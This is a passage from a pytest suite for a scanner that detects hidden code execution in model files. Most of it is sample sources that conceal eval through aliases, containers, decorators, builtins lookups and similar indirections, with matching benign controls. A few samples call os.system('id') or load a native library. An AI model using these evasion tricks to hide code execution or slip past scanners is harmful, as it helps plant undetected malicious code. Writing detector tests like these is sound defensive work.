            (b"\x00\xffdef framing():\n    return None\ncallbacks = [eval]\ncallbacks.pop()('1+1')\n"),
            (
                b"\x00\xffdef framing():\n"
                b"    return None\n"
                b"callbacks = [len, eval]\n"
                b"callbacks.pop(0)\n"
                b"callbacks[0]('1+1')\n"
            ),
            (
                b"\x00\xffdef run(callback):\n"
                b"    return callback('1+1')\n"
                b"callbacks = [len, run]\n"
                b"callbacks.pop(0)\n"
                b"callbacks[0](eval)\n"
            ),
            (b"\x00\xffeval = len\ndef payload():\n    global eval\n    del eval\n    return eval('1+1')\npayload()\n"),
            (
                b"\x00\xffclass H:\n"
                b"    @classmethod\n"
                b"    def run(cls, callback):\n"
                b"        return callback('1+1')\n"
                b"H.run(eval)\n"
            ),
            (b"\x00\xffdef deco(_class):\n    return eval\n@deco\nclass C:\n    pass\nC('1+1')\n"),
            (b"\x00\xffclass H:\n    @property\n    def sink(self):\n        return eval\nH().sink('1+1')\n"),
            (
                b"\x00\xffclass H:\n"
                b"    def run(self, callback):\n"
                b"        return callback('1+1')\n"
                b"Alias = H\n"
                b"Alias().run(eval)\n"
            ),
            (b"__builtins__.__dict__.pop('eval')('1+1')\n"),
            b"\x00\xffcallbacks = []\ncallbacks += [eval]\ncallbacks[0]('1+1')\n",
            b"callbacks = []\nalias = callbacks\ncallbacks += [eval]\nalias[0]('1+1')\n",
            b"\x00\xffdef run(g=getattr):\n    g(__builtins__, 'eval')('1+1')\nrun()\n",
            (b"\x00\xffdef run(g=getattr):\n    return g(__builtins__, 'eval')('1+1')\nrun()\n"),
            (b"\x00\xffdef run(callback):\n    callback('1+1')\ndef outer(*funcs):\n    funcs[0](eval)\nouter(run)\n"),
            (
                b"\x00\xffdef run(callback):\n"
                b"    return callback('1+1')\n"
                b"def outer(*functions):\n"
                b"    return functions[0](eval)\n"
                b"outer(run)\n"
            ),
            b"\x00\xff(lambda callback: callback('1+1'))(eval)\n",
            b"(lambda callback: callback('1+1'))(eval)\n",
            b"\x00\xffglobals().update({'sink': eval})\nsink('1+1')\n",
            b"\x00\xffglobals().update(sink=eval)\nsink('1+1')\n",
            b"\x00\xfffor _index, callback in enumerate([eval]):\n    callback('1+1')\n",
            (b"\x00\xffdef payload():\n    for _index, callback in enumerate([eval]):\n        callback('1+1')\n"),
            (
                b"\x00\xffasync def get_callback():\n"
                b"    return eval\n"
                b"async def main():\n"
                b"    (await get_callback())('1+1')\n"
            ),
            (
                b"\x00\xffasync def get_callback():\n"
                b"    return eval\n"
                b"async def payload():\n"
                b"    (await get_callback())('1+1')\n"
            ),
            b"\x00\xffnext(iter([eval]))('1+1')\n",
            (b"\x00\xffdef payload():\n    return next(iter([eval]))('1+1')\n"),
            (b"\x00\xffdef payload():\n    return next(iter([]), eval)('1+1')\n"),
            b"\x00\xffcallbacks = list([eval])\ncallbacks[0]('1+1')\n",
            (b"\x00\xffdef payload():\n    callbacks = list([eval])\n    return callbacks[0]('1+1')\n"),
            b"\x00\xffcallbacks = dict(sink=eval)\ncallbacks['sink']('1+1')\n",
            (b"\x00\xffdef payload():\n    callbacks = dict(run=eval)\n    return callbacks['run']('1+1')\n"),
            b"\x00\xffmatch [eval]:\n    case [sink] | (sink,):\n        sink('1+1')\n",
            (
                b"\x00\xffdef payload():\n"
                b"    match [eval]:\n"
                b"        case [callback] | (callback,):\n"
                b"            callback('1+1')\n"
            ),
            (b"\x00\xffdef run(callbacks=[]):\n    callbacks.append(eval)\n    return callbacks[0]('1+1')\nrun()\n"),
            (b"callbacks = {'run': eval}\nfor callback in callbacks.values():\n    callback('1+1')\n"),
            (b"callbacks = {**{'run': eval}}\ncallbacks['run']('1+1')\n"),
            (b"callbacks = [len, eval]\ncallbacks[1:][0]('1+1')\n"),
            (b"callbacks = [len] + [eval]\ncallbacks[1]('1+1')\n"),
            (b"callbacks = [] + [eval]\ncallbacks[0]('1+1')\n"),
            (b"def run(callback):\n    callback('1+1')\ncallbacks = [] + [run]\ncallbacks[0](eval)\n"),
            (b"class C:\n    def __call__(self, callback):\n        callback('1+1')\nC()(eval)\n"),
            (b"class C:\n    def __new__(cls):\n        return eval\nC()('1+1')\n"),
            (b"callbacks = {eval}\nfor callback in callbacks:\n    callback('1+1')\n"),
            (b"import builtins as b\nb.getattr(__builtins__, 'eval')('1+1')\n"),
            (b"import builtins as b\nb.vars(__builtins__)['eval']('1+1')\n"),
            (b"def configure():\n    globals()['sink'] = eval\nconfigure()\nsink('1+1')\n"),
            (b"import operator\noperator.call(eval, '1+1')\n"),
            (b"from operator import call as invoke\ninvoke(eval, '1+1')\n"),
            (b"name = f'eval'\ngetattr(__builtins__, name)('1+1')\n"),
            (b"callbacks = {'run': eval}\ncallbacks.setdefault('run')('1+1')\n"),
            b"callbacks = {'safe': len}\ncallbacks.get('run', eval)('1+1')\n",
            b"def get_sink():\n    return eval\ncallbacks = {}\ncallbacks.get('run', get_sink)()('1+1')\n",
            (b"callbacks = {'run': eval}\ndict.get(callbacks, 'run')('1+1')\n"),
            (b"callbacks = [eval]\nlist.__getitem__(callbacks, 0)('1+1')\n"),
            (b"staticmethod(eval)('1+1')\n"),
            (b"def run():\n    list(map(lambda callback: callback('1+1'), [eval]))\nrun()\n"),
            (b"def callbacks():\n    yield eval\nfor callback in callbacks():\n    callback('1+1')\n"),
            (b"from functools import reduce\nreduce(lambda _value, callback: callback('1+1'), [eval], None)\n"),
            (b"try:\n    raise Exception(eval)\nexcept Exception as error:\n    error.args[0]('1+1')\n"),
            (b"type(eval).__call__(eval, '1+1')\n"),
            (b"def annotated(value: eval):\n    pass\nannotated.__annotations__['value']('1+1')\n"),
        ],
    )
    def test_scan_model_detects_dangerous_builtins_across_callable_summaries(self, data: bytes) -> None:
        _assert_eval_builtin_detected(data)

    @pytest.mark.parametrize(
        "source",
        [
            "callbacks = [callback for callback in [eval]]\ncallbacks[0]('1+1')\n",
            "callbacks = [callback for callback in [len, eval]]\ncallbacks[1]('1+1')\n",
            "for _index, callback in zip([0], [eval]):\n    callback('1+1')\n",
            (
                "class Base:\n"
                "    def run(self, callback):\n"
                "        return callback('1+1')\n"
                "class Child(Base):\n"
                "    def execute(self):\n"
                "        return super().run(eval)\n"
                "Child().execute()\n"
            ),
            (
                "class Dangerous:\n"
                "    def run(self, callback):\n"
                "        return callback('1+1')\n"
                "class Safe:\n"
                "    def run(self, callback):\n"
                "        return len([])\n"
                "class Child(Dangerous, Safe):\n"
                "    def execute(self):\n"
                "        return super().run(eval)\n"
                "Child().execute()\n"
            ),
            "import operator\noperator.methodcaller('__call__', '1+1')(eval)\n",
            ("import operator\ninvoke = operator.methodcaller\ninvoke('__call__', '1+1')(eval)\n"),
            "from operator import attrgetter\nattrgetter('__call__')(eval)('1+1')\n",
            "callbacks = []\ncallbacks.insert(0, eval)\ncallbacks[0]('1+1')\n",
            "callbacks = [len]\nalias = callbacks\nalias.insert(1, eval)\ncallbacks[1]('1+1')\n",
            "callbacks = {}\ncallbacks.update({'run': eval})\ncallbacks['run']('1+1')\n",
            "callbacks = {'run': len}\nalias = callbacks\nalias.update(run=eval)\ncallbacks['run']('1+1')\n",
            "callbacks = {'run': eval}\nfor _name, callback in callbacks.items():\n    callback('1+1')\n",
            "import operator\noperator.getitem([eval], 0)('1+1')\n",
            "from operator import getitem\ngetitem([eval], 0)('1+1')\n",
            "callbacks = [len]\ncallbacks.__setitem__(0, eval)\ncallbacks[0]('1+1')\n",
            "callbacks = {'run': len}\ndict.__setitem__(callbacks, 'run', eval)\ncallbacks['run']('1+1')\n",
            "callbacks = [eval, len]\ncallbacks.reverse()\ncallbacks[1]('1+1')\n",
            "iter([eval]).__next__()('1+1')\n",
            "[eval][::-1][0]('1+1')\n",
            "([eval] * 2)[1]('1+1')\n",
            "([eval] * 100)[99]('1+1')\n",
            "next(iter({'run': eval}.values()))('1+1')\n",
            "((callback := eval), callback)[1]('1+1')\n",
        ],
    )
    def test_dangerous_builtin_alias_regressions(self, source: str) -> None:
        tree = ast.parse(source)

        findings = JITScriptDetector._dangerous_builtin_calls_in_tree(tree)

        assert "eval" in findings

    @pytest.mark.parametrize(
        "source",
        [
            "callbacks = [callback for callback in [len]]\ncallbacks[0]([])\nunused = eval\n",
            "callbacks = [callback for callback in [len, eval]]\ncallbacks[0]([])\n",
            ("zip = lambda *_args: [(0, len)]\nfor _index, callback in zip([0], [eval]):\n    callback([])\n"),
            (
                "class Base:\n"
                "    def run(self, callback):\n"
                "        return callback('1+1')\n"
                "class Helper:\n"
                "    def run(self, callback):\n"
                "        return len([])\n"
                "class Child(Base):\n"
                "    def execute(self):\n"
                "        super = lambda: Helper()\n"
                "        return super().run(eval)\n"
                "Child().execute()\n"
            ),
            (
                "class Dangerous:\n"
                "    def run(self, callback):\n"
                "        return callback('1+1')\n"
                "class Safe:\n"
                "    def run(self, callback):\n"
                "        return len([])\n"
                "class Child(Safe, Dangerous):\n"
                "    def execute(self):\n"
                "        return super().run(eval)\n"
                "Child().execute()\n"
            ),
            (
                "import operator\n"
                "operator = type('Safe', (), {'methodcaller': lambda *_args: lambda callback: len})\n"
                "operator.methodcaller('__call__', '1+1')(eval)\n"
            ),
            "import operator\noperator.attrgetter('__name__')(eval)\n",
            (
                "import operator\n"
                "invoke = operator.methodcaller\n"
                "invoke = lambda *_args: lambda callback: len\n"
                "invoke('__call__', '1+1')(eval)\n"
            ),
            "callbacks = []\ncallbacks.insert(0, len)\ncallbacks[0]([])\nunused = eval\n",
            "callbacks = [eval]\ncallbacks.insert(0, len)\ncallbacks[0]([])\n",
            "callbacks = {}\ncallbacks.update({'run': len})\ncallbacks['run']([])\nunused = eval\n",
            "callbacks = {'run': eval}\ncallbacks.update(run=len)\ncallbacks['run']([])\n",
            "callbacks = {'run': len}\nfor _name, callback in callbacks.items():\n    callback([])\nunused = eval\n",
            "import operator\noperator.getitem([len], 0)([])\nunused = eval\n",
            (
                "import operator\n"
                "operator = type('Safe', (), {'getitem': lambda _items, _index: len})\n"
                "operator.getitem([eval], 0)([])\n"
            ),
            "callbacks = [eval]\ncallbacks.__setitem__(0, len)\ncallbacks[0]([])\n",
            "callbacks = {'run': eval}\ndict.__setitem__(callbacks, 'run', len)\ncallbacks['run']([])\n",
            "callbacks = [eval, len]\ncallbacks.reverse()\ncallbacks[0]([])\n",
            "callbacks = [eval]\ncallbacks.clear()\ncallbacks.append(len)\ncallbacks[0]([])\n",
            "iter([len]).__next__()([])\nunused = eval\n",
            "[len][::-1][0]([])\nunused = eval\n",
            "([len] * 2)[1]([])\nunused = eval\n",
            "([len] * 100)[99]([])\nunused = eval\n",
            "next(iter({'run': len}.values()))([])\nunused = eval\n",
            "((callback := len), callback)[1]([])\nunused = eval\n",
        ],
    )
    def test_dangerous_builtin_alias_regressions_avoid_false_positives(self, source: str) -> None:
        tree = ast.parse(source)

        findings = JITScriptDetector._dangerous_builtin_calls_in_tree(tree)

        assert "eval" not in findings

    @pytest.mark.parametrize(
        "data",
        [
            (
                b"\x00\xffsink = len\n"
                b"def configure():\n"
                b"    global sink\n"
                b"    sink = eval\n"
                b"run = configure\n"
                b"run = lambda: None\n"
                b"run()\n"
                b"sink([])\n"
            ),
            b"\x00\xffdef get_callback():\n    return eval\nget_callback()\n",
            b"\x00\xffdef get_callback():\n    return len\nget_callback()([])\n",
            (
                b"\x00\xffcallbacks = [eval]\n"
                b"def configure():\n"
                b"    global callbacks\n"
                b"    callbacks = [len]\n"
                b"configure()\n"
                b"callbacks[0]([])\n"
            ),
            (b"\x00\xffdef benign():\n    runner = map\n    runner = len\n    return runner([])\n"),
            (
                b"\x00\xffdef benign():\n"
                b"    map = lambda callback, values: values\n"
                b"    runner = map\n"
                b"    return runner(eval, ['1+1'])\n"
            ),
            b"\x00\xffdef benign(eval):\n    return eval.__getattribute__('__call__')('1+1')\n",
            (
                b"\x00\xffdef benign():\n"
                b"    object = type('Safe', (), {'__getattribute__': lambda *_args: len})\n"
                b"    return object.__getattribute__(eval, '__call__')([])\n"
            ),
            b"\x00\xffdef run(callback):\n    return callback([])\nrun(len)\nunused = eval\n",
            b"\x00\xffclass H:\n    callbacks = [eval]\n    callbacks = [len]\nH.callbacks[0]([])\n",
            b"\x00\xfflocals = lambda: {}\nlocals()['sink'] = eval\nsink = len\nsink([])\n",
            (b"\x00\xffdef framing():\n    return None\nlocals()['sink'] = eval\nlocals()['sink'] = len\nsink([])\n"),
            (
                b"\x00\xffdef benign(holder):\n"
                b"    holder.callbacks = [eval]\n"
                b"    holder.callbacks = [len]\n"
                b"    return holder.callbacks[0]([])\n"
            ),
            b"\x00\xffdef run(callback):\n    eval = len\n    eval([])\nrun(open)\n",
            (
                b"\x00\xfffrom builtins import getattr as lookup\n"
                b"lookup = lambda *_args: len\n"
                b"lookup(__builtins__, 'eval')([])\n"
            ),
            (
                b"\x00\xfffrom builtins import map as apply\n"
                b"apply = lambda callback, values: values\n"
                b"list(apply(eval, ['1+1']))\n"
            ),
            (
                b"\x00\xffclass H:\n"
                b"    def __init__(self):\n"
                b"        self.sink = eval\n"
                b"        self.sink = len\n"
                b"H().sink([])\n"
            ),
            (b"\x00\xffdef benign():\n    eval = len\n    del eval\n    return eval('1+1')\n"),
            (
                b"\x00\xffdef benign():\n"
                b"    try:\n"
                b"        raise ValueError\n"
                b"    except Exception as eval:\n"
                b"        pass\n"
                b"    return eval('1+1')\n"
            ),
            b"\x00\xffdef run(callback):\n    return callback([])\nrun(*[len])\nunused = eval\n",
            (b"\x00\xffdef run(callback=None):\n    return callback([])\nrun(**{'callback': len})\nunused = eval\n"),
            (
                b"\x00\xffdef run(callback):\n"
                b"    return callback([])\n"
                b"holder.run = run\n"
                b"holder.run(len)\n"
                b"unused = eval\n"
            ),
            (
                b"\x00\xffclass H:\n"
                b"    def run(self, callback):\n"
                b"        return callback([])\n"
                b"H().run(len)\n"
                b"unused = eval\n"
            ),
            (b"\x00\xffdef benign():\n    run = lambda callback: callback([])\n    return run(len)\nunused = eval\n"),
            (
                b"\x00\xffclass H:\n"
                b"    def __init__(self, callback):\n"
                b"        self.sink = callback\n"
                b"H(len).sink([])\n"
                b"unused = eval\n"
            ),
            (b"\x00\xffclass B:\n    sink = eval\nclass H(B):\n    sink = len\nH().sink([])\n"),
            (b"\x00\xffdef benign():\n    first, *rest = [eval, len]\n    return rest[0]([])\n"),
            b"\x00\xffdef get():\n    return len\nget()([])\nunused = eval\n",
            (
                b"\x00\xffdef run(callback):\n"
                b"    return callback([])\n"
                b"callbacks = [run]\n"
                b"callbacks[0](len)\n"
                b"unused = eval\n"
            ),
            (
                b"\x00\xffdef run(callback):\n"
                b"    return callback('1+1')\n"
                b"callbacks = [run]\n"
                b"callbacks[0] = len\n"
                b"callbacks[0]([])\n"
                b"unused = eval\n"
            ),
            (b"\x00\xffdef run(getter):\n    return getter(__builtins__, 'eval')([])\nrun(lambda *_args: len)\n"),
            (
                b"\x00\xffdef framing():\n"
                b"    return None\n"
                b"callbacks = []\n"
                b"callbacks.append(len)\n"
                b"callbacks[0]([])\n"
                b"unused = eval\n"
            ),
            (
                b"\x00\xffdef framing():\n"
                b"    return None\n"
                b"globals()['sink'] = eval\n"
                b"globals()['sink'] = len\n"
                b"globals()['sink']([])\n"
            ),
            (
                b"\x00\xffclass H:\n"
                b"    def run(self, callback):\n"
                b"        return callback([])\n"
                b"H.run(H(), len)\n"
                b"unused = eval\n"
            ),
            (
                b"\x00\xffimport builtins\n"
                b"getattr = lambda *_args: {'eval': len}\n"
                b"getattr(builtins, '__dict__')['eval']([])\n"
                b"unused = eval\n"
            ),
            (
                b"\x00\xffclass C:\n"
                b"    def __enter__(self):\n"
                b"        return len\n"
                b"    def __exit__(self, *_args):\n"
                b"        pass\n"
                b"with C() as sink:\n"
                b"    sink([])\n"
                b"unused = eval\n"
            ),
            (
                b"\x00\xffclass C:\n"
                b"    async def __aenter__(self):\n"
                b"        return len\n"
                b"    async def __aexit__(self, *_args):\n"
                b"        pass\n"
                b"async def payload():\n"
                b"    async with C() as sink:\n"
                b"        sink([])\n"
                b"unused = eval\n"
            ),
            (b"\x00\xffdef deco(function):\n    return len\n@deco\ndef sink():\n    pass\nsink([])\nunused = eval\n"),
            (
                b"\x00\xffdef framing():\n"
                b"    return None\n"
                b"callbacks = [eval]\n"
                b"callbacks.pop()\n"
                b"callbacks.append(len)\n"
                b"callbacks[0]([])\n"
            ),
            (b"\x00\xffdef framing():\n    return None\ncallbacks = [eval, len]\ncallbacks.pop(0)\ncallbacks[0]([])\n"),
            (
                b"\x00\xffdef run(callback):\n"
                b"    return callback('1+1')\n"
                b"callbacks = [run, len]\n"
                b"callbacks.pop(0)\n"
                b"callbacks[0]([])\n"
                b"unused = eval\n"
            ),
            (
                b"\x00\xffeval = len\n"
                b"def benign():\n"
                b"    global eval\n"
                b"    del eval\n"
                b"    eval = len\n"
                b"    return eval([])\n"
                b"benign()\n"
            ),
            (
                b"\x00\xffclass H:\n"
                b"    @classmethod\n"
                b"    def run(cls, callback):\n"
                b"        return callback([])\n"
                b"H.run(len)\n"
                b"unused = eval\n"
            ),
            (b"\x00\xffdef deco(_class):\n    return len\n@deco\nclass C:\n    pass\nC([])\nunused = eval\n"),
            (
                b"\x00\xffclass H:\n"
                b"    @property\n"
                b"    def sink(self):\n"
                b"        return len\n"
                b"H().sink([])\n"
                b"unused = eval\n"
            ),
            (
                b"\x00\xffclass H:\n"
                b"    def run(self, callback):\n"
                b"        return callback([])\n"
                b"Alias = H\n"
                b"Alias().run(len)\n"
                b"unused = eval\n"
            ),
            (b"__builtins__.__dict__.pop('len')([])\nunused = eval\n"),
            b"\x00\xffcallbacks = []\ncallbacks += [len]\ncallbacks[0]([])\nunused = eval\n",
            b"callbacks = []\ncallbacks += [len]\ncallbacks[0]([])\nunused = eval\n",
            b"callbacks = (len,)\nalias = callbacks\ncallbacks += (eval,)\nalias[1]('1+1')\n",
            b"\x00\xffdef run(g=getattr):\n    g(__builtins__, 'len')([])\nrun()\nunused = eval\n",
            b"\x00\xffdef run(g=lambda *_args: len):\n    return g(__builtins__, 'eval')([])\nrun()\nunused = eval\n",
            (
                b"\x00\xffdef run(callback):\n"
                b"    callback([])\n"
                b"def outer(*funcs):\n"
                b"    funcs[0](len)\n"
                b"outer(run)\n"
                b"unused = eval\n"
            ),
            (
                b"\x00\xffdef run(callback):\n"
                b"    return callback([])\n"
                b"def outer(*functions):\n"
                b"    return functions[0](len)\n"
                b"outer(run)\n"
                b"unused = eval\n"
            ),
            b"\x00\xff(lambda callback: callback([]))(len)\nunused = eval\n",
            b"(lambda callback: callback([]))(len)\nunused = eval\n",
            b"\x00\xffglobals().update({'sink': len})\nsink([])\nunused = eval\n",
            b"\x00\xffglobals().update(sink=len)\nsink([])\nunused = eval\n",
            b"\x00\xffglobals().update({'sink': eval})\nglobals().update({'sink': len})\nsink([])\n",
            b"\x00\xfffor _index, callback in enumerate([len]):\n    callback([])\nunused = eval\n",
            (
                b"\x00\xffdef payload():\n"
                b"    for _index, callback in enumerate([len]):\n"
                b"        callback([])\n"
                b"unused = eval\n"
            ),
            (
                b"\x00\xffasync def get_callback():\n"
                b"    return len\n"
                b"async def main():\n"
                b"    (await get_callback())([])\n"
                b"unused = eval\n"
            ),
            (
                b"\x00\xffasync def get_callback():\n"
                b"    return len\n"
                b"async def payload():\n"
                b"    (await get_callback())([])\n"
                b"unused = eval\n"
            ),
            b"\x00\xffnext(iter([len]))([])\nunused = eval\n",
            b"\x00\xffdef payload():\n    return next(iter([len]))([])\nunused = eval\n",
            b"\x00\xffdef payload():\n    return next(iter([]), len)([])\nunused = eval\n",
            b"\x00\xffcallbacks = list([len])\ncallbacks[0]([])\nunused = eval\n",
            b"\x00\xffdef payload():\n    callbacks = list([len])\n    return callbacks[0]([])\nunused = eval\n",
            b"\x00\xffcallbacks = dict(sink=len)\ncallbacks['sink']([])\nunused = eval\n",
            (
                b"\x00\xffdef payload():\n"
                b"    callbacks = dict(run=len)\n"
                b"    return callbacks['run']([])\n"
                b"unused = eval\n"
            ),
            b"\x00\xffmatch [len]:\n    case [sink] | (sink,):\n        sink([])\nunused = eval\n",
            (
                b"\x00\xffdef payload():\n"
                b"    match [len]:\n"
                b"        case [callback] | (callback,):\n"
                b"            callback([])\n"
                b"unused = eval\n"
            ),
            (
                b"\x00\xffdef run(callbacks=[]):\n"
                b"    callbacks.append(len)\n"
                b"    return callbacks[0]([])\n"
                b"run()\n"
                b"unused = eval\n"
            ),
            (b"callbacks = {'run': len}\nfor callback in callbacks.values():\n    callback([])\nunused = eval\n"),
            (b"callbacks = {**{'run': len}}\ncallbacks['run']([])\nunused = eval\n"),
            (b"callbacks = [eval, len]\ncallbacks[1:][0]([])\n"),
            (b"callbacks = [eval] + [len]\ncallbacks[1]([])\n"),
            (b"callbacks = {**{'run': {'inner': eval}}, 'run': len}\ncallbacks['run']([])\n"),
            (
                b"def run(callback):\n"
                b"    callback('1+1')\n"
                b"callbacks = {**{'run': run}, 'run': len}\n"
                b"callbacks['run']([])\n"
                b"unused = eval\n"
            ),
            (b"class C:\n    def __call__(self, callback):\n        callback([])\nC()(len)\nunused = eval\n"),
            (b"class C:\n    def __new__(cls):\n        return len\nC()([])\nunused = eval\n"),
            (
                b"class C:\n"
                b"    def __new__(cls):\n"
                b"        return len\n"
                b"    def __call__(self, callback):\n"
                b"        callback('1+1')\n"
                b"C()(eval)\n"
            ),
            (b"callbacks = {len}\nfor callback in callbacks:\n    callback([])\nunused = eval\n"),
            (b"import builtins as b\nb.getattr(__builtins__, 'len')([])\nunused = eval\n"),
            (b"import builtins as b\nb.vars(__builtins__)['len']([])\nunused = eval\n"),
            (b"def configure():\n    globals()['sink'] = len\nconfigure()\nsink([])\nunused = eval\n"),
            (b"import operator\noperator.call(len, [])\nunused = eval\n"),
            (
                b"import operator\n"
                b"class Safe:\n"
                b"    call = staticmethod(lambda callback, value: value)\n"
                b"operator = Safe\n"
                b"operator.call(eval, '1+1')\n"
            ),
            (b"name = f'len'\ngetattr(__builtins__, name)([])\nunused = eval\n"),
            (b"callbacks = {'run': len}\ncallbacks.setdefault('run', eval)([])\n"),
            b"callbacks = {'run': len}\ncallbacks.get('run', eval)('1+1')\n",
            (b"callbacks = {'run': len}\ndict.get(callbacks, 'run')([])\nunused = eval\n"),
            (b"callbacks = [len]\nlist.__getitem__(callbacks, 0)([])\nunused = eval\n"),
            (b"staticmethod(len)([])\nunused = eval\n"),
            (b"callbacks = {-1: eval}\ncallbacks.pop()('1+1')\n"),
            (b"callbacks = [eval]\nlist.get(callbacks, 0)('1+1')\n"),
            (b"list(map(lambda callback: callback([]), [len]))\nunused = eval\n"),
            (b"def callbacks():\n    yield len\nfor callback in callbacks():\n    callback([])\nunused = eval\n"),
            (
                b"from functools import reduce\n"
                b"reduce(lambda _value, callback: callback([]), [len], None)\n"
                b"unused = eval\n"
            ),
            (b"try:\n    raise Exception(len)\nexcept Exception as error:\n    error.args[0]([])\nunused = eval\n"),
            (b"type(len).__call__(len, [])\nunused = eval\n"),
            (
                b"from __future__ import annotations\n"
                b"def annotated(value: eval):\n"
                b"    pass\n"
                b"annotated.__annotations__['value']('1+1')\n"
            ),
        ],
    )
    def test_scan_model_avoids_false_positives_across_callable_summaries(self, data: bytes) -> None:
        _assert_no_critical_builtin_findings(data)

    @pytest.mark.parametrize(
        ("data", "expected"),
        [
            (b"def get():\n    return {b'x': eval}\nget()[b'x']('1+1')\n", True),
            (
                b"def get():\n    return {b'x': len, b'unused': eval}\nget()[b'x']([])\n",
                False,
            ),
        ],
    )
    def test_scan_model_serializes_non_json_function_container_keys(
        self,
        data: bytes,
        expected: bool,
    ) -> None:
        detector = JITScriptDetector()

        findings = detector._extract_and_check_python_code(
            data,
            "Generic Python",
            "payload.py",
            include_full_source=True,
        )

        assert (
            any(finding.type == "dangerous_builtin" and finding.builtin == "eval" for finding in findings) is expected
        )

    def test_scan_model_keeps_late_full_source_candidates_after_priority_import(self) -> None:
        """An early priority import must not hide an aliased dangerous call in the middle of a large source."""
        detector = JITScriptDetector()
        padding = b"padding = 0\n" * (
            jit_script_module._MAX_PRIORITY_EMBEDDED_PYTHON_SNIPPET_BYTES // len(b"padding = 0\n") + 1
        )
        data = (
            b"import asyncio\n"
            + padding
            + b"def payload():\n    import os as alias\n    return alias.system('id')\n"
            + padding
        )

        candidates = jit_script_module._candidate_embedded_python_snippets(data, include_full_source=True)
        findings = detector._extract_and_check_python_code(
            data,
            "Generic Python",
            "payload.py",
            include_full_source=True,
        )

        assert len(candidates) <= jit_script_module._MAX_EMBEDDED_PYTHON_SOURCE_START_PROBES + 2
        assert any(
            finding.type == "code_execution_pattern" and finding.pattern == "OS command execution detected"
            for finding in findings
        )

    @pytest.mark.parametrize(
        ("callable_name", "expected_dangerous"),
        [("eval", True), ("len", False)],
    )
    def test_scan_model_keeps_late_block_candidates_after_priority_import(
        self,
        callable_name: str,
        expected_dangerous: bool,
    ) -> None:
        """An early priority import must not starve a later non-priority function block."""
        detector = JITScriptDetector()
        leading_blocks = b"".join(
            f"def harmless_{index}():\n    return {index}\n}}\x00".encode()
            for index in range(jit_script_module._MAX_EMBEDDED_PYTHON_SOURCE_START_PROBES + 6)
        )
        data = (
            b"import asyncio\n\x00"
            + leading_blocks
            + b"def payload():\n    runner = "
            + callable_name.encode()
            + b"\n    return runner('1+1')\n}\x00"
        )

        candidates = jit_script_module._candidate_embedded_python_snippets(data, include_full_source=True)
        findings = detector._extract_and_check_python_code(
            data,
            "Generic Python",
            "payload.py",
            include_full_source=True,
        )

        assert len(candidates) <= jit_script_module._MAX_EMBEDDED_PYTHON_SOURCE_START_PROBES + 2
        assert (
            any(finding.type == "dangerous_builtin" and finding.builtin == "eval" for finding in findings)
            is expected_dangerous
        )

    def test_scan_model_keeps_unrelated_native_load_after_safe_runpy_overwrite(self) -> None:
        """A safe runpy member overwrite must not suppress an unrelated ctypes call."""
        data = b"\x00\xffimport runpy\nrunpy.run_path = print\nimport ctypes\nctypes.CDLL('libpayload.so')\n"

        assert "Native library loading detected" in _execution_patterns(data)

    def test_scan_model_keeps_other_runpy_member_after_safe_deferred_overwrite(self) -> None:
        """Call-specific runpy suppression must not erase a different dangerous member."""
        data = (
            b"from __future__ import annotations\n"
            b"import runpy as alias\n"
            b"alias.run_path = print\n"
            b"alias.run_path('safe')\n"
            b"alias.run_module('payload')\n"
        )

        assert "Dynamic module execution detected" in _execution_patterns(data, "payload.py")

    def test_scan_model_does_not_decode_unbounded_binary_for_suppression(
        self,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        """Suppression analysis must not allocate character offsets for the full model blob."""
        detector = JITScriptDetector()
        original_decode = jit_script_module._decode_utf8_with_byte_offsets

        def reject_unbounded_decode(data: bytes) -> tuple[str, list[int]]:
            assert len(data) <= jit_script_module._MAX_PRIORITY_EMBEDDED_PYTHON_SNIPPET_BYTES
            return original_decode(data)

        monkeypatch.setattr(jit_script_module, "_decode_utf8_with_byte_offsets", reject_unbounded_decode)
        data = b"import runpy\n" + b"\x00" * jit_script_module._MAX_PRIORITY_EMBEDDED_PYTHON_SNIPPET_BYTES

        findings = detector._extract_and_check_python_code(
            data,
            "Generic Python",
            "payload.bin",
            include_full_source=True,
        )

        assert not any(finding.type == "code_execution_pattern" for finding in findings)

    def test_scan_model_keeps_late_dangerous_call_after_safe_middle_call(self) -> None:
        """A safe middle call must not stop replay before a later dangerous member."""
        padding = _priority_snippet_padding()
        data = (
            b"\x00\xffimport runpy as rp\n"
            + padding
            + b"original = rp.run_path\nrp.run_path = print\nimport builtins\n"
            + b"builtins.delattr = lambda *args: None\n"
            + b"delattr(rp, 'run_path')\nrp.__dict__.setdefault('run_path', original)\n"
            + b"rp.run_path('safe')\n"
            + padding
            + b"rp.run_module('payload')\n"
            + padding
        )

        assert "Dynamic module execution detected" in _execution_patterns(data)

    @pytest.mark.parametrize(
        "data",
        [
            (
                b"import webbrowser as wb\n"
                b"try:\n    unknown()\n    wb.open = print\nexcept Exception:\n    pass\n"
                b"wb.open('https://example.invalid')\n"
            ),
            (
                b"import webbrowser as wb\n"
                b"def print(*args):\n    return wb.open(*args)\n"
                b"wb.open = print\nwb.open('https://example.invalid')\n"
            ),
        ],
    )
    def test_scan_model_keeps_dangerous_typed_call_when_safe_overwrite_is_unproven(self, data: bytes) -> None:
        assert "Web browser launch detected" in _execution_patterns(data, "payload.py")

    @pytest.mark.parametrize(
        ("data", "expected_pattern"),
        [
            (
                b"import runpy as rp\ndef arm():\n    global print\n    print = eval\n"
                b"arm()\nrp.run_path = print\n((rp).run_path)('payload.py')\n",
                "Dynamic module execution detected",
            ),
            (
                b"import runpy as rp\nbuiltins = fake\n"
                b"builtins.setattr(rp, 'run_path', print)\n((rp).run_path)('payload.py')\n",
                "Dynamic module execution detected",
            ),
            (
                b"import runpy as rp\nvars = lambda _: {}\nvars(rp).pop('run_path', None)\n"
                b"rp.__dict__.setdefault('run_path', print)\n((rp).run_path)('payload.py')\n",
                "Dynamic module execution detected",
            ),
            (
                b"import webbrowser as wb\ntry:\n    missing.attr = print\n    wb.open = print\n"
                b"except Exception:\n    pass\nwb.open('https://example.invalid')\n",
                "Web browser launch detected",
            ),
        ],
    )
    def test_scan_model_keeps_call_when_safe_overwrite_proof_is_untrusted(
        self,
        data: bytes,
        expected_pattern: str,
    ) -> None:
        assert expected_pattern in _execution_patterns(data, "payload.py")

    @pytest.mark.parametrize(
        ("source", "expected_pattern"),
        [
            pytest.param(
                b"import webbrowser as wb\nactual = wb\ntry:\n    wb = object()\n"
                b"except Exception:\n    pass\nwb.open = print\nactual.open('https://example.invalid')\n",
                "Web browser launch detected",
                id="test_scan_model_keeps_original_alias_after_uncertain_try_rebind",
            ),
            pytest.param(
